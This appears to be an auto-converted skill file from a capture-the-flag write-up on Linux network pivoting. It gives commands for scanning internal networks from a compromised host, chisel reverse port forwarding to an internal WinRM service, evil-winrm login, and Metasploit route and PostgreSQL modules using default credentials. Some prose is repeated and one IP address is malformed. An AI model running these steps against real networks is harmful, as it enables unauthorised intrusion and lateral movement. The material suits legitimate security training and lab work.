---
id: challenge-linux-pivoting-2e3e19
name: linux pivoting
description: After entering remote machine, we can enumerate and search other networks. Before that if the target machine does not have nmap, we can upload the binary to target machine. When we're ready, let's investigate the network as follow.
category: pwn
triggers: [linux pivoting, general, unknown, linux, pivoting]
tools: [nmap, curl, wget, evil-winrm]
artifacts: [.conf]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-exploit-notes-4f6503db5e5c
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# linux pivoting

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-exploit-notes-4f6503db5e5c.json` (`TECH-3F9B684EB1D71005`)
**Source validation:** `imported`

## When to use

- linux pivoting
- general
- Unknown

## Steps

### 1. Enumerate Network in Remote Machine

After entering remote machine, we can enumerate and search other networks. Before that if the target machine does not have nmap, we can upload the binary to target machine. When we're ready, let's investigate the network as follow.

```bash
# Linux 64-bit
wget https://github.com/andrew-d/static-binaries/raw/master/binaries/linux/x86_64/nmap
```

### 2. Enumerate Network in Remote Machine (command 2)

After entering remote machine, we can enumerate and search other networks. Before that if the target machine does not have nmap, we can upload the binary to target machine. When we're ready, let's investigate the network as follow.

```bash
# ARP cache
arp -a

# Network hosts, ip addresses
cat /etc/hosts
cat /etc/resolv.conf
nmcli dev show

# Network ranges
nmap {target_ip}-255
nmap {target_ip}-255
for i in {1..255}; do (ping -c 1 10.0.0.${i} | grep "bytes from" &); done

# Port scan
nmap {target_ip}
nmap {target_ip}
for i in {1..65535}; do (echo > /dev/tcp/{target_ip}/$i) >/dev/null 2>&1 && echo $i is open; done
```

### 3. Access to Not Directly Accessible Host

If we find host and port but cannot directly access from local machine, we can accomplish that by reverse port forwarding. For example, assume we found another host {target_ip} and port 5985 in remote machine, then we want to connect the port on the host. Execute the following commands on each machine. Now we can access to {target_ip}:5985 from local machine as follow. After that we can connect to the service. For details, please refer to Port Forwarding with Chisel.

```bash
# In local machine
chisel server -p 9999 --reverse

# In remote machine
# replace "{target_ip}" with your local ip address
chisel client {target_ip}:9999 R:5985:{target_ip}:5985
```

### 4. Access to Not Directly Accessible Host (command 2)

If we find host and port but cannot directly access from local machine, we can accomplish that by reverse port forwarding. For example, assume we found another host {target_ip} and port 5985 in remote machine, then we want to connect the port on the host. Execute the following commands on each machine. Now we can access to {target_ip}:5985 from local machine as follow. After that we can connect to the service. For details, please refer to Port Forwarding with Chisel.

```bash
nmap -p 5985 localhost

# Result
PORT     STATE SERVICE
5985/tcp open  wsman
```

### 5. Access to Not Directly Accessible Host (command 3)

If we find host and port but cannot directly access from local machine, we can accomplish that by reverse port forwarding. For example, assume we found another host {target_ip} and port 5985 in remote machine, then we want to connect the port on the host. Execute the following commands on each machine. Now we can access to {target_ip}:5985 from local machine as follow. After that we can connect to the service. For details, please refer to Port Forwarding with Chisel.

```bash
evil-winrm -u username -p password -i localhost
```

### 6. Basic Flow with Metasploit, Meterpreter

After modifying the routing table, you can fetch information using the IP (e.g. {target_ip}) in msfconsole. For example: Socks Proxy It is an intermediate server that supports relaying networking traffic between two machines. msfconsole msf> use auxiliary/server/socks_proxy msf> run srvhost=127.0.0.1 srvport=9050 version=4a Check if the socks proxy is running as a background job. msf> jobs Stop the socks proxy msf> jobs -k After that, you can use the localhost using tools like curl, proxychain

```bash
msfconsole
msf> use auxiliary/...
msf> run

msf> background

# Upgrade the latest session to meterpreter
msf> sessions -u -1
# Interact with the latest session (meterpreter)
msf> sessions -i -1

# Resolve the remote hostname to an ip address
meterpreter> resolve 

# Background the meterpreter session
meterpreter> background

# Configure the routing table to the destination for {target_ip} (outputted ip of the "resolve" command) to the latest opened session.
msf> route add {target_ip}/32 -1

# Configure the routing table to the other destination for {target_ip} (e.g. written in /.dockerenv) to the latest opened session.
msf> route add {target_ip}/32 -1

# Print the routing table
msf> route print
```

### 7. Basic Flow with Metasploit, Meterpreter (command 2)

After modifying the routing table, you can fetch information using the IP (e.g. {target_ip}) in msfconsole. For example: Socks Proxy It is an intermediate server that supports relaying networking traffic between two machines. msfconsole msf> use auxiliary/server/socks_proxy msf> run srvhost=127.0.0.1 srvport=9050 version=4a Check if the socks proxy is running as a background job. msf> jobs Stop the socks proxy msf> jobs -k After that, you can use the localhost using tools like curl, proxychain

```bash
# PostgreSQL
msf> use auxiliary/scanner/postgres/postgres_schemadump
msf> run postgres://postgres:postgres@{target_ip}/postgres

msf> use auxiliary/admin/postgres/postgres_sql
msf> run postgres://postgres:postgres@172.28.101/postgres sql='select * from '
```

## Placeholders to review

`ARP`, `PORT`, `STATE`, `SERVICE`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
